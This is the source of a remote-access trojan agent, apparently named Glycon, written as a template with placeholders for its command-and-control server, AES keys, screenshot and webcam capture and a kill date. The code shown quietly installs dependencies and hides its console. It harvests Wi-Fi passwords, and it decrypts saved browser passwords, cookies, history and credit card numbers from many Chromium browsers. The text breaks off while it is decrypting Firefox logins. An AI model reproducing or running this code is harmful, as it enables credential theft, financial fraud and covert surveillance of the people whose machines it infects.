import sys
import subprocess
import platform
import random
from datetime import datetime, timedelta
import traceback
import os
import ctypes
import tempfile
import getpass

ENABLE_FILE_LOGGING = {file_logging}

def _get_safe_username():
    for fn in (
        lambda: getpass.getuser(),
        lambda: os.getlogin(),
        lambda: os.environ.get("USER") or os.environ.get("USERNAME"),
    ):
        try:
            val = fn()
            if val:
                return str(val)
        except Exception:
            continue
    return "unknown"

def _get_safe_privilege():
    try:
        user_str = _get_safe_username()
        if platform.system() == "Windows":
            if user_str.upper() == "SYSTEM":
                return "SYSTEM"
            try:
                if ctypes.windll.shell32.IsUserAnAdmin():
                    return "admin"
            except Exception:
                pass
            return "user"
        else:
            if hasattr(os, "getuid") and os.getuid() == 0:
                return "admin"
            return "user"
    except Exception:
        return "user"

def _log_to_public(msg):
    if not ENABLE_FILE_LOGGING:
        return
    try:
        log_dir = os.environ.get("PUBLIC", "C:\\Users\\Public") if platform.system() == "Windows" else tempfile.gettempdir()
        with open(os.path.join(log_dir, "glycon_agent.log"), "a") as f:
            f.write(f"{{datetime.now()}}: {{msg}}\n")
    except Exception:
        pass

if not ENABLE_FILE_LOGGING:
    try:
        _old_dir = os.environ.get("PUBLIC", "C:\\Users\\Public") if platform.system() == "Windows" else "/tmp"
        _old_log = os.path.join(_old_dir, "glycon_agent.log")
        if os.path.exists(_old_log):
            os.remove(_old_log)
    except Exception:
        pass

_log_to_public("--- SCRIPT LOADED ---")

# --- PATH OPTIMIZATION ---
try:
    c_dir = os.path.dirname(os.path.realpath(sys.argv[0]))
    for p in [os.path.join(c_dir, 'Lib', 'site-packages'), os.path.join(c_dir, 'site-packages'), c_dir]:
        if os.path.exists(p) and p not in sys.path: sys.path.insert(0, p)
    for f in os.listdir(c_dir):
        if f.endswith('.zip'):
            zp = os.path.join(c_dir, f)
            if zp not in sys.path: sys.path.insert(0, zp)
except: pass

def _refresh_import_paths(purge_mod=None):
    """Invalidate import caches and refresh site-packages so newly installed packages load in-process."""
    try:
        import importlib
        import site
        if purge_mod:
            root_mod = purge_mod.split('.')[0]
            for k in list(sys.modules.keys()):
                if k == root_mod or k.startswith(root_mod + '.'):
                    sys.modules.pop(k, None)
        importlib.invalidate_caches()
        for sp_getter in (getattr(site, 'getsitepackages', None), getattr(site, 'getusersitepackages', None)):
            if callable(sp_getter):
                try:
                    res = sp_getter()
                    paths = [res] if isinstance(res, str) else (res or [])
                    for p in paths:
                        if p and os.path.exists(p):
                            site.addsitedir(p)
                            if p not in sys.path:
                                sys.path.insert(0, p)
                except Exception:
                    pass
    except Exception:
        pass

def install_module(module_name, pip_name=None, force=False, timeout_sec=35, prefer_binary=False):
    """Helper function to install missing modules with timeout so pip never hangs the agent."""
    pip_name = pip_name or module_name
    base_flags = ["--disable-pip-version-check", "--no-input", "-q"]
    if prefer_binary:
        base_flags.append("--only-binary=:all:")
    base_attempts = [
        [sys.executable, "-m", "pip", "install"] + base_flags,
        [sys.executable, "-m", "pip", "install", "--break-system-packages"] + base_flags,
        [sys.executable, "-m", "pip", "install", "--user"] + base_flags,
        [sys.executable, "-m", "pip", "install", "--user", "--break-system-packages"] + base_flags,
    ]
    for base_cmd in base_attempts:
        try:
            _log_to_public(f"Installing module: {{pip_name}} (force={{force}}, cmd={{' '.join(base_cmd)}})")
            cmd = list(base_cmd)
            if force:
                cmd.extend(["--force-reinstall", "--no-cache-dir"])
            cmd.append(pip_name)
            subprocess.check_call(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=timeout_sec)
            _refresh_import_paths(purge_mod=module_name if force else None)
            _log_to_public(f"Successfully installed {{pip_name}}")
            return True
        except subprocess.TimeoutExpired:
            _log_to_public(f"Timeout installing {{pip_name}} after {{timeout_sec}}s")
            break
        except subprocess.CalledProcessError as e:
            _log_to_public(f"Attempt failed for {{pip_name}}: {{e}}")
            continue
        except Exception as e:
            _log_to_public(f"Unexpected error installing {{pip_name}}: {{e}}")
            break
    return False

# Core modules required for C2 communications, socket telemetry, and encryption
required_modules = [
    ('urllib3', None),
    ('Crypto', 'pycryptodome'),
    ('requests', None),
    ('psutil', None),
    ('socketio', 'python-socketio'),
    ('websocket', 'websocket-client'),
]

# Lightweight optional GUI modules for screenshots / remote desktop / keylogger
optional_modules = [
    ('PIL', 'Pillow'),
    ('mss', None),
    ('pyautogui', None),
    ('keyboard', 'pynput'),
]

# Heavy media modules (opencv, numpy, scipy, sounddevice) are loaded lazily on demand
# so startup never hangs downloading or compiling 100MB+ wheels on macOS/Linux.
lazy_media_modules = {{
    'cv2': 'opencv-python-headless',
    'numpy': 'numpy',
    'sounddevice': 'sounddevice',
    'scipy': 'scipy',
}}

def _ensure_lazy_module(module_name, pip_name=None):
    try:
        _verify_module(module_name)
        return True
    except Exception:
        target_pip = pip_name or lazy_media_modules.get(module_name) or module_name
        if install_module(module_name, target_pip, force=False, timeout_sec=45, prefer_binary=True):
            try:
                _verify_module(module_name)
                return True
            except Exception:
                pass
        return False

def _verify_module(module):
    if module == 'cv2':
        import cv2
        if not hasattr(cv2, '__version__'):
            raise AttributeError("cv2 broken")
    elif module == 'wintypes':
        import ctypes
        from ctypes import wintypes
    elif module == 'datetime':
        from datetime import datetime, timedelta
    elif module == 'xml.etree.ElementTree':
        import xml.etree.ElementTree as ET
    elif module == 'Crypto':
        try:
            from Crypto.Cipher import AES
            from Crypto.Util.Padding import pad, unpad
        except ImportError:
            try:
                from Cryptodome.Cipher import AES
                from Cryptodome.Util.Padding import pad, unpad
            except ImportError:
                from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    elif module == 'keyboard':
        from pynput import keyboard
    elif module == 'PIL':
        import PIL.Image
    else:
        __import__(module.split('.')[0])

# Check and install missing modules in-process without unnecessary exit/restart
restart_required = False
for module, pip_name in required_modules:
    try:
        _verify_module(module)
    except (ImportError, AttributeError, SyntaxError) as e:
        force = not isinstance(e, ImportError)
        _log_to_public(f"Module {{module}} failed: {{e}}. Reinstalling (force={{force}})...")
        if install_module(module, pip_name or module, force=force):
            try:
                _verify_module(module)
            except Exception:
                restart_required = True
        elif module == 'Crypto':
            # Fallback to cryptography if pycryptodome failed
            if install_module('cryptography', 'cryptography', force=False):
                try:
                    _verify_module(module)
                except Exception:
                    restart_required = True
    except Exception as e:
        _log_to_public(f"Non-fatal init warning for {{module}}: {{e}}")

for module, pip_name in optional_modules:
    try:
        _verify_module(module)
    except (ImportError, AttributeError, SyntaxError) as e:
        force = not isinstance(e, ImportError)
        _log_to_public(f"Optional module {{module}} missing: {{e}}. Attempting install...")
        install_module(module, pip_name or module, force=force)
    except Exception as e:
        _log_to_public(f"Non-fatal init warning for optional module {{module}}: {{e}}")

if restart_required:
    is_frozen = getattr(sys, 'frozen', False)
    script_path = os.path.abspath(sys.argv[0]) if sys.argv and sys.argv[0] not in ('-c', '') else ''
    can_exec_file = is_frozen or (script_path and os.path.isfile(script_path))
    if can_exec_file:
        _log_to_public("Restarting agent...")
        try:
            import time
            time.sleep(1)
            cmd = ([sys.executable] + sys.argv[1:]) if is_frozen else ([sys.executable, script_path] + sys.argv[1:])
            _log_to_public(f"Restarting with command: {{cmd}}")
            if platform.system() == 'Windows':
                subprocess.Popen(cmd, creationflags=0x00000008 | 0x00000200, close_fds=True)
                sys.exit(0)
            else:
                os.execv(sys.executable, cmd)
        except Exception as e:
            _log_to_public(f"Restart failed, continuing in current process: {{e}}")

# Standard library imports (always available even if third-party packages are missing)
import os
import sys
import json
import base64
import sqlite3
import time
import platform
import subprocess
import random
import io
import logging
import shutil
import ctypes
import socket
import threading
import select
import configparser
import xml.etree.ElementTree as ET
import tempfile
import multiprocessing
import signal
import getpass

if platform.system() == 'Windows':
    try:
        import winreg
        from ctypes import wintypes
    except Exception:
        winreg = None
        wintypes = None
else:
    winreg = None
    wintypes = None

# Third-party imports (isolated so one missing package does not prevent others from loading)
try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception as e:
    print(f"Failed to import urllib3: {{e}}")

try:
    import requests
except Exception as e:
    print(f"Failed to import requests: {{e}}")

try:
    import psutil
except Exception as e:
    psutil = None
    print(f"Failed to import psutil: {{e}}")

try:
    import socketio as socketio
except Exception as e:
    socketio = None
    print(f"Failed to import socketio: {{e}}")

try:
    import websocket
except Exception as e:
    websocket = None
    print(f"Failed to import websocket: {{e}}")

AES = None
pad = None
unpad = None
_HAS_PYCRYPTODOME = False
_HAS_CRYPTOGRAPHY = False

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad, unpad
    _HAS_PYCRYPTODOME = True
except ImportError:
    try:
        from Cryptodome.Cipher import AES
        from Cryptodome.Util.Padding import pad, unpad
        _HAS_PYCRYPTODOME = True
    except ImportError:
        try:
            from cryptography.hazmat.primitives.ciphers import Cipher as _CryptographyCipher, algorithms as _CryptographyAlgorithms, modes as _CryptographyModes
            from cryptography.hazmat.primitives import padding as _CryptographyPadding
            _HAS_CRYPTOGRAPHY = True
        except ImportError as e:
            print(f"Failed to import module: {{e}}")

try:
    import pyautogui
    pyautogui.FAILSAFE = False
except Exception as e:
    pyautogui = None
    _log_to_public(f"pyautogui unavailable: {{e}}")

# Calculate DPI scale factor for accurate mouse positioning on high DPI displays
def get_scale_factor():
    try:
        if platform.system() == 'Windows' and pyautogui is not None:
            user32 = ctypes.windll.user32
            physical_width = user32.GetSystemMetrics(0)
            physical_height = user32.GetSystemMetrics(1)
            virtual_width, virtual_height = pyautogui.size()
            scale_x = physical_width / virtual_width
            scale_y = physical_height / virtual_height
            return scale_x, scale_y
        else:
            # For other platforms, assume 1:1 scaling
            return 1.0, 1.0
    except Exception:
        return 1.0, 1.0

SCALE_X, SCALE_Y = get_scale_factor()

try:
    from pynput import keyboard
except Exception as e:
    keyboard = None
    _log_to_public(f"pynput.keyboard unavailable: {{e}}")

try:
    from PIL import Image
except Exception as e:
    Image = None
    _log_to_public(f"PIL unavailable: {{e}}")

try:
    import numpy as np
except Exception as e:
    np = None
    _log_to_public(f"numpy unavailable: {{e}}")

try:
    import cv2
except Exception as e:
    cv2 = None
    _log_to_public(f"cv2 unavailable: {{e}}")

print("Core modules initialized successfully!")
    

def main():
    

    if platform.system() == 'Windows':
        try:
            # Get the handle to the current console window
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                # FreeConsole() detaches the process from its console
                # This is more effective than just hiding the window for SendInput()
                ctypes.windll.kernel32.FreeConsole()
                
                # Alternatively, if you want to keep the console but hide it:
                # ctypes.windll.user32.ShowWindow(hwnd, 0) # SW_HIDE
        except Exception as e:
            pass # Silent fail as there might not be a console

    


# ======================
# Configuration
# ======================
class Config:
    def __init__(self):
        self.C2_SERVER = "{server_url}"
        self.AES_KEY = {aes_key}
        self.AES_IV = {aes_iv}
        self.USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        self.CHECKIN_INTERVAL = {checkin_interval}
        self.SOCKS5_PORT = 1080
        self.MAX_UPLOAD_SIZE = 10 * 1024 * 1024
        self.DEBUG = True
        self.TAKE_SCREENSHOTS = {take_screenshots}
        self.SCREENSHOT_FREQUENCY = {screenshot_frequency}
        self.TAKE_WEBCAM = {take_webcam}
        self.WEBCAM_FREQUENCY = {webcam_frequency}
        self.KILLDATE_ENABLED = {killdate_enabled}
        self.KILLDATE = "{killdate}" if {killdate_enabled} else ""


# ======================
# Encryption
# ======================
class Crypto:
    def __init__(self, key, iv):
        if len(key) not in {{16, 24, 32}}:
            raise ValueError(f"Invalid AES key length ({{len(key)}} bytes)")
        if len(iv) != 16:
            raise ValueError(f"Invalid AES IV length ({{len(iv)}} bytes)")
        self.key = key
        self.iv = iv

    def encrypt(self, data):
        raw_bytes = json.dumps(data).encode()
        if _HAS_PYCRYPTODOME and AES is not None:
            cipher = AES.new(self.key, AES.MODE_CBC, self.iv)
            padded_data = pad(raw_bytes, AES.block_size)
            ct_bytes = cipher.encrypt(padded_data)
            return base64.b64encode(ct_bytes).decode()
        elif _HAS_CRYPTOGRAPHY:
            padder = _CryptographyPadding.PKCS7(128).padder()
            padded_data = padder.update(raw_bytes) + padder.finalize()
            cipher = _CryptographyCipher(_CryptographyAlgorithms.AES(self.key), _CryptographyModes.CBC(self.iv))
            encryptor = cipher.encryptor()
            ct_bytes = encryptor.update(padded_data) + encryptor.finalize()
            return base64.b64encode(ct_bytes).decode()
        else:
            raise RuntimeError("No AES encryption backend available (install pycryptodome or cryptography)")

    def decrypt(self, enc_data):
        ct = base64.b64decode(enc_data)
        if _HAS_PYCRYPTODOME and AES is not None:
            cipher = AES.new(self.key, AES.MODE_CBC, self.iv)
            pt = cipher.decrypt(ct)
            return json.loads(unpad(pt, AES.block_size))
        elif _HAS_CRYPTOGRAPHY:
            cipher = _CryptographyCipher(_CryptographyAlgorithms.AES(self.key), _CryptographyModes.CBC(self.iv))
            decryptor = cipher.decryptor()
            padded_pt = decryptor.update(ct) + decryptor.finalize()
            unpadder = _CryptographyPadding.PKCS7(128).unpadder()
            pt = unpadder.update(padded_pt) + unpadder.finalize()
            return json.loads(pt)
        else:
            raise RuntimeError("No AES decryption backend available (install pycryptodome or cryptography)")

# ======================
# Credential Harvester
# ======================
class CredentialHarvester:
    @staticmethod
    def get_wifi_passwords():
        try:
            profiles = []
            results = subprocess.check_output(['netsh', 'wlan', 'show', 'profiles']).decode('utf-8', errors='ignore').split('\n')
            profiles = [line.split(":")[1].strip() for line in results if "All User Profile" in line]

            wifi_passwords = []
            for profile in profiles:
                try:
                    password_result = subprocess.check_output(
                        ['netsh', 'wlan', 'show', 'profile', profile, 'key=clear']
                    ).decode('utf-8', errors='ignore').split('\n')
                    password = [line.split(":")[1].strip() for line in password_result if "Key Content" in line][0]
                    wifi_passwords.append({{
                        "ssid": profile,
                        "password": password
                    }})
                except:
                    continue

            return wifi_passwords
        except:
            return []

    @staticmethod
    def get_browser_credentials():
        """Extract browser passwords and history using browserextractor logic"""
        try:
            # Import and use the Browsers class from browserextractor
            # Browsers class code is embedded directly in the agent template
            # to avoid external module dependencies

            import os
            import sqlite3
            import json
            import base64
            import shutil
            import requests
            import zipfile
            import io
            import time
            import random
            from typing import Union
            try:
                import win32crypt
                from win32crypt import CryptUnprotectData
            except ImportError:
                win32crypt = None
                CryptUnprotectData = None

            class Browsers:
                def __init__(self):
                    home_dir = os.path.expanduser('~')
                    self.appdata = os.getenv('LOCALAPPDATA') or os.path.join(home_dir, 'AppData', 'Local')
                    self.roaming = os.getenv('APPDATA') or os.path.join(home_dir, 'AppData', 'Roaming')
                    if platform.system() == 'Darwin':
                        app_sup = os.path.join(home_dir, 'Library', 'Application Support')
                        self.browsers = {{
                            'google-chrome': os.path.join(app_sup, 'Google', 'Chrome'),
                            'microsoft-edge': os.path.join(app_sup, 'Microsoft Edge'),
                            'brave': os.path.join(app_sup, 'BraveSoftware', 'Brave-Browser'),
                            'vivaldi': os.path.join(app_sup, 'Vivaldi'),
                            'opera': os.path.join(app_sup, 'com.operasoftware.Opera'),
                            'firefox': 'firefox'
                        }}
                        self.firefox_profile_dirs = [
                            os.path.join(app_sup, 'Firefox', 'Profiles'),
                        ]
                    elif platform.system() == 'Linux':
                        cfg_dir = os.path.join(home_dir, '.config')
                        self.browsers = {{
                            'google-chrome': os.path.join(cfg_dir, 'google-chrome'),
                            'chromium': os.path.join(cfg_dir, 'chromium'),
                            'microsoft-edge': os.path.join(cfg_dir, 'microsoft-edge'),
                            'brave': os.path.join(cfg_dir, 'BraveSoftware', 'Brave-Browser'),
                            'vivaldi': os.path.join(cfg_dir, 'vivaldi'),
                            'opera': os.path.join(cfg_dir, 'opera'),
                            'firefox': 'firefox'
                        }}
                        self.firefox_profile_dirs = [
                            os.path.join(home_dir, '.mozilla', 'firefox'),
                            os.path.join(home_dir, 'snap', 'firefox', 'common', '.mozilla', 'firefox'),
                        ]
                    else:
                        self.browsers = {{
                            'kometa': self.appdata + '\\Kometa\\User Data',
                            'orbitum': self.appdata + '\\Orbitum\\User Data',
                            'cent-browser': self.appdata + '\\CentBrowser\\User Data',
                            '7star': self.appdata + '\\7Star\\7Star\\User Data',
                            'sputnik': self.appdata + '\\Sputnik\\Sputnik\\User Data',
                            'vivaldi': self.appdata + '\\Vivaldi\\User Data',
                            'google-chrome-sxs': self.appdata + '\\Google\\Chrome SxS\\User Data',
                            'google-chrome': self.appdata + '\\Google\\Chrome\\User Data',
                            'epic-privacy-browser': self.appdata + '\\Epic Privacy Browser\\User Data',
                            'microsoft-edge': self.appdata + '\\Microsoft\\Edge\\User Data',
                            'uran': self.appdata + '\\uCozMedia\\Uran\\User Data',
                            'yandex': self.appdata + '\\Yandex\\YandexBrowser\\User Data',
                            'brave': self.appdata + '\\BraveSoftware\\Brave-Browser\\User Data',
                            'iridium': self.appdata + '\\Iridium\\User Data',
                            'opera': self.roaming + '\\Opera Software\\Opera Stable',
                            'opera-gx': self.roaming + '\\Opera Software\\Opera GX Stable',
                            'coc-coc': self.appdata + '\\CocCoc\\Browser\\User Data',
                            'firefox': 'firefox'  # Special marker - handled separately
                        }}
                        
                        # Firefox profile directories (checked separately)
                        self.firefox_profile_dirs = [
                            os.path.join(self.roaming, 'Mozilla', 'Firefox', 'Profiles'),
                            os.path.join(self.appdata, 'Mozilla', 'Firefox', 'Profiles')
                        ]

                    self.profiles = [
                        'Default',
                        'Profile 1',
                        'Profile 2',
                        'Profile 3',
                        'Profile 4',
                        'Profile 5',
                    ]

                    # Initialize data structures to collect results
                    self.credentials_data = []
                    self.history_data = []
                    self.temp_path = os.path.join(tempfile.gettempdir(), "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=10)))
                    if not os.path.exists(self.temp_path):
                        os.makedirs(self.temp_path)
                    # Create Browser subdirectory for cookie storage
                    self.browser_output_dir = os.path.join(self.temp_path, "Browser")
                    if not os.path.exists(self.browser_output_dir):
                        os.makedirs(self.browser_output_dir)
                    print("Starting browser data collection...")

                    # FIXED: Process sequentially instead of with threads to avoid:
                    # 1. Database locking issues (can't read files while browser has them open)
                    # 2. Race conditions when accessing shared data structures
                    # 3. Lambda closure issues with loop variables
                    
                    for name, path in self.browsers.items():
                        if not os.path.isdir(path):
                            print(f"Browser path not found: {{path}}")
                            continue

                        print(f"Processing browser: {{name}} at {{path}}")
                        
                        # FIXED: Get master key for this browser (may differ per profile in some cases)
                        master_key = self.get_master_key(os.path.join(path, 'Local State'))

                        for profile in self.profiles:
                            # FIXED: Copy database files to temp location before reading to avoid locking
                            # Process each data type sequentially
                            if master_key:
                                try:
                                    self._process_passwords(name, path, profile, master_key)
                                except Exception as e:
                                    print(f"Error processing passwords for {{name}} {{profile}}: {{e}}")
                                
                                try:
                                    self._process_cookies(name, path, profile, master_key)
                                except Exception as e:
                                    print(f"Error processing cookies for {{name}} {{profile}}: {{e}}")

                            try:
                                self._process_history(name, path, profile)
                            except Exception as e:
                                print(f"Error processing history for {{name}} {{profile}}: {{e}}")
                            
                            if master_key:
                                try:
                                    self._process_credit_cards(name, path, profile, master_key)
                                except Exception as e:
                                    print(f"Error processing credit cards for {{name}} {{profile}}: {{e}}")

                    print(f"Browser data collection complete. Credentials: {{len(self.credentials_data)}}, History: {{len(self.history_data)}}")

                    # Process Firefox separately (has different profile structure)
                    self._process_firefox_browser()

                    print(f"Final browser data collection complete. Credentials: {{len(self.credentials_data)}}, History: {{len(self.history_data)}}")

                def get_master_key(self, path: str):
                    try:
                        with open(path, "r", encoding="utf-8") as f: local_state = json.load(f)
                        import ctypes; from ctypes import wintypes
                        class DATA_BLOB(ctypes.Structure): _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]
                        encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]
                        p_in = DATA_BLOB(len(encrypted_key), ctypes.create_string_buffer(encrypted_key))
                        p_out = DATA_BLOB()
                        if ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(p_in), None, None, None, None, 0, ctypes.byref(p_out)):
                            k = ctypes.string_at(p_out.pbData, p_out.cbData)
                            ctypes.windll.kernel32.LocalFree(p_out.pbData)
                            return k
                        return None
                    except: return None
                def decrypt_password(self, buff: bytes, master_key: bytes):
                    try:
                        if not buff: return ""
                        if buff.startswith(b"v10") or buff.startswith(b"v11"):
                            iv, payload = buff[3:15], buff[15:]
                            cipher = AES.new(master_key, AES.MODE_GCM, iv)
                            return cipher.decrypt_and_verify(payload[:-16], payload[-16:]).decode(errors="ignore")
                        import ctypes; from ctypes import wintypes
                        class DATA_BLOB(ctypes.Structure): _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]
                        p_in = DATA_BLOB(len(buff), ctypes.create_string_buffer(buff)); p_out = DATA_BLOB()
                        if ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(p_in), None, None, None, None, 0, ctypes.byref(p_out)):
                            v = ctypes.string_at(p_out.pbData, p_out.cbData)
                            ctypes.windll.kernel32.LocalFree(p_out.pbData)
                            return v.decode(errors="ignore")
                        return ""
                    except: return ""
                def _copy_db_to_temp(self, db_path):
                    """Copy database file to temp location to avoid locking issues"""
                    if not os.path.isfile(db_path):
                        return None
                    temp_file = self.create_temp()
                    shutil.copy2(db_path, temp_file)
                    return temp_file

                def _process_passwords(self, name: str, path: str, profile: str, master_key: bytes):
                    """Process passwords - FIXED: copy to temp before reading"""
                    if name == 'opera' or name == 'opera-gx':
                        db_path = os.path.join(path, 'Login Data')
                    else:
                        db_path = os.path.join(path, profile, 'Login Data')
                    
                    # Copy to temp to avoid locking
                    temp_db = self._copy_db_to_temp(db_path)
                    if not temp_db:
                        return
                    
                    try:
                        conn = sqlite3.connect(temp_db)
                        cursor = conn.cursor()
                        cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
                        for results in cursor.fetchall():
                            if not results[0] or (not results[1] and not results[2]):
                                continue
                            url = results[0]
                            login = results[1]
                            password = self.decrypt_password(results[2], master_key)
                            self.credentials_data.append({{
                                "browser": name,
                                "profile": profile,
                                "url": url,
                                "username": login,
                                "password": password
                            }})
                        cursor.close()
                        conn.close()
                    finally:
                        # Clean up temp file
                        if temp_db and os.path.exists(temp_db):
                            try:
                                os.remove(temp_db)
                            except:
                                pass

                def _process_cookies(self, name: str, path: str, profile: str, master_key: bytes):
                    """Process cookies - FIXED: copy to temp before reading"""
                    if name == 'opera' or name == 'opera-gx':
                        db_path = os.path.join(path, 'Network', 'Cookies')
                        if not os.path.exists(db_path):
                            db_path = os.path.join(path, 'Cookies')
                    else:
                        db_path = os.path.join(path, profile, 'Network', 'Cookies')
                        if not os.path.exists(db_path):
                            db_path = os.path.join(path, profile, 'Cookies')
                    
                    # Copy to temp to avoid locking
                    temp_db = self._copy_db_to_temp(db_path)
                    if not temp_db:
                        return
                    
                    try:
                        conn = sqlite3.connect(temp_db)
                        cursor = conn.cursor()
                        cookie_file_path = os.path.join(self.browser_output_dir, "cookies.txt")
                        with open(cookie_file_path, 'a', encoding="utf-8") as f:
                            f.write(f"\nBrowser: {{name}}     Profile: {{profile}}\n\n")
                            for res in cursor.execute("SELECT host_key, name, path, encrypted_value, expires_utc FROM cookies").fetchall():
                                host_key, c_name, c_path, encrypted_value, expires_utc = res
                                value = self.decrypt_password(encrypted_value, master_key)
                                if host_key and c_name and value != "":
                                    f.write(f"{{host_key}}\t{{'FALSE' if expires_utc == 0 else 'TRUE'}}\t{{c_path}}\t{{'FALSE' if host_key.startswith('.') else 'TRUE'}}\t{{expires_utc}}\t{{c_name}}\t{{value}}\n")
                        cursor.close()
                        conn.close()
                    finally:
                        # Clean up temp file
                        if temp_db and os.path.exists(temp_db):
                            try:
                                os.remove(temp_db)
                            except:
                                pass

                def _process_history(self, name: str, path: str, profile: str):
                    """Process history - already had temp file copy, kept that approach"""
                    if name == 'opera' or name == 'opera-gx':
                        db_path = os.path.join(path, 'History')
                    else:
                        db_path = os.path.join(path, profile, 'History')
                    
                    # Copy to temp to avoid locking
                    temp_db = self._copy_db_to_temp(db_path)
                    if not temp_db:
                        print(f"History file not found: {{db_path}}")
                        return
                    
                    print(f"Processing history for {{name}} profile {{profile}}: {{db_path}}")
                    try:
                        conn = sqlite3.connect(temp_db)
                        cursor = conn.cursor()
                        results = cursor.execute("SELECT url, visit_count, title, last_visit_time FROM urls").fetchall()
                        print(f"Found {{len(results)}} history entries for {{name}}")
                        for res in results:
                            url, visit_count, title, last_visit_time = res
                            self.history_data.append({{
                                "browser": name,
                                "profile": profile,
                                "url": url,
                                "visit_count": visit_count,
                                "title": title or "",
                                "last_visit_time": last_visit_time or 0
                            }})
                        cursor.close()
                        conn.close()
                    finally:
                        # Clean up temp file
                        if temp_db and os.path.exists(temp_db):
                            try:
                                os.remove(temp_db)
                            except:
                                pass
                    print(f"History collection complete for {{name}}, total entries: {{len(self.history_data)}}")

                def _process_credit_cards(self, name: str, path: str, profile: str, master_key: bytes):
                    """Process credit cards - FIXED: copy to temp before reading"""
                    if name in ['opera', 'opera-gx']:
                        db_path = os.path.join(path, 'Web Data')
                    else:
                        db_path = os.path.join(path, profile, 'Web Data')
                    
                    # Copy to temp to avoid locking
                    temp_db = self._copy_db_to_temp(db_path)
                    if not temp_db:
                        return
                    
                    try:
                        conn = sqlite3.connect(temp_db)
                        cursor = conn.cursor()
                        cc_file_path = os.path.join(self.browser_output_dir, "cc's.txt")
                        with open(cc_file_path, 'a', encoding="utf-8") as f:
                            if os.path.getsize(cc_file_path) == 0:
                                f.write("Name on Card  |  Expiration Month  |  Expiration Year  |  Card Number  |  Date Modified\n\n")
                            for res in cursor.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards").fetchall():
                                name_on_card, expiration_month, expiration_year, card_number_encrypted = res
                                card_number = self.decrypt_password(card_number_encrypted, master_key)
                                f.write(f"{{name_on_card}}  |  {{expiration_month}}  |  {{expiration_year}}  |  {{card_number}}\n")
                        cursor.close()
                        conn.close()
                    finally:
                        # Clean up temp file
                        if temp_db and os.path.exists(temp_db):
                            try:
                                os.remove(temp_db)
                            except:
                                pass

                # Keep old method names for compatibility but they now call the fixed versions
                def passwords(self, name: str, path: str, profile: str):
                    # This is called by the old code path - just get master key and process
                    master_key = self.get_master_key(path + '\\Local State')
                    if master_key:
                        self._process_passwords(name, path, profile, master_key)

                def cookies(self, name: str, path: str, profile: str):
                    master_key = self.get_master_key(path + '\\Local State')
                    if master_key:
                        self._process_cookies(name, path, profile, master_key)

                def history(self, name: str, path: str, profile: str):
                    self._process_history(name, path, profile)

                def credit_cards(self, name: str, path: str, profile: str):
                    master_key = self.get_master_key(path + '\\Local State')
                    if master_key:
                        self._process_credit_cards(name, path, profile, master_key)

                def create_zip_and_send(self):
                    # No longer needed - data is collected directly into self.credentials and self.history
                    pass

                def create_zip(self, file_paths: list, zip_path: str):
                    with zipfile.ZipFile(zip_path, 'w') as zipf:
                        for file in file_paths:
                            if os.path.isfile(file):
                                zipf.write(file, os.path.basename(file))

                def create_temp(self, _dir: Union[str, os.PathLike] = None):
                    if _dir is None:
                        _dir = tempfile.gettempdir()
                    if not os.path.exists(_dir):
                        os.makedirs(_dir)
                    file_name = ''.join(random.SystemRandom().choice('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789') for _ in range(random.randint(10, 20)))
                    path = os.path.join(_dir, file_name)
                    open(path, "x").close()
                    return path

                def _process_firefox_browser(self):
                    try:
                        import ctypes
                        from ctypes import wintypes
                        print("Processing Firefox browser data...")
                        
                        firefox_profiles = []
                        for profile_dir in self.firefox_profile_dirs:
                            if os.path.exists(profile_dir):
                                for item in os.listdir(profile_dir):
                                    profile_path = os.path.join(profile_dir, item)
                                    if os.path.isdir(profile_path):
                                        firefox_profiles.append(profile_path)
                        
                        if not firefox_profiles:
                            print("No Firefox profiles found")
                            return
                        
                        # Find nss3.dll
                        nss_path = None
                        potential_paths = [
                            os.path.join(os.environ.get('ProgramFiles', 'C:\\Program Files'), 'Mozilla Firefox', 'nss3.dll'),
                            os.path.join(os.environ.get('ProgramFiles(x86)', 'C:\\Program Files (x86)'), 'Mozilla Firefox', 'nss3.dll'),
                        ]
                        for path in potential_paths:
                            if os.path.exists(path):
                                nss_path = path
                                break
                        
                        nss = None
                        if nss_path:
                            try:
                                # We need to set the DLL directory to load dependencies of nss3.dll
                                try:
                                    os.add_dll_directory(os.path.dirname(nss_path))
                                except AttributeError:
                                    # Old Python version
                                    pass
                                nss = ctypes.CDLL(nss_path)
                            except Exception as e:
                                print(f"Failed to load nss3.dll: {{e}}")

                        # SECItem structure for NSS calls
                        class SECItem(ctypes.Structure):
                            _fields_ = [('type', ctypes.c_uint), ('data', ctypes.c_void_p), ('len', ctypes.c_uint)]

                        for profile_path in firefox_profiles:
                            print(f"Processing Firefox profile: {{profile_path}}")
                            
                            # Initialize NSS for this profile
                            initialized = False
                            if nss:
                                try:
                                    # NSS_Init expects the profile directory path
                                    if nss.NSS_Init(profile_path.encode('utf-8')) == 0:
                                        initialized = True
                                    else:
                                        print(f"NSS_Init failed for profile: {{profile_path}}")
                                except Exception as e:
                                    print(f"Error initializing NSS: {{e}}")

                            # Process passwords (logins.json)
                            try:
                                logins_db = os.path.join(profile_path, 'logins.json')
                                if os.path.exists(logins_db):
                                    with open(logins_db, 'r', encoding='utf-8') as f:
                                        logins_data = json.load(f)
                                        if 'logins' in logins_data:
                                            for entry in logins_data['logins']:
                                                enc_user = entry.get('encryptedUsername', '')
                                                enc_pass = entry.get('encryptedPassword', '')
                                                
                                                user = entry.get('username', '')
                                                password = entry.get('password', '')
                                                
                                                # If user/password are empty in logins.json, they are likely in the encrypted fields
                                                if initialized and nss:
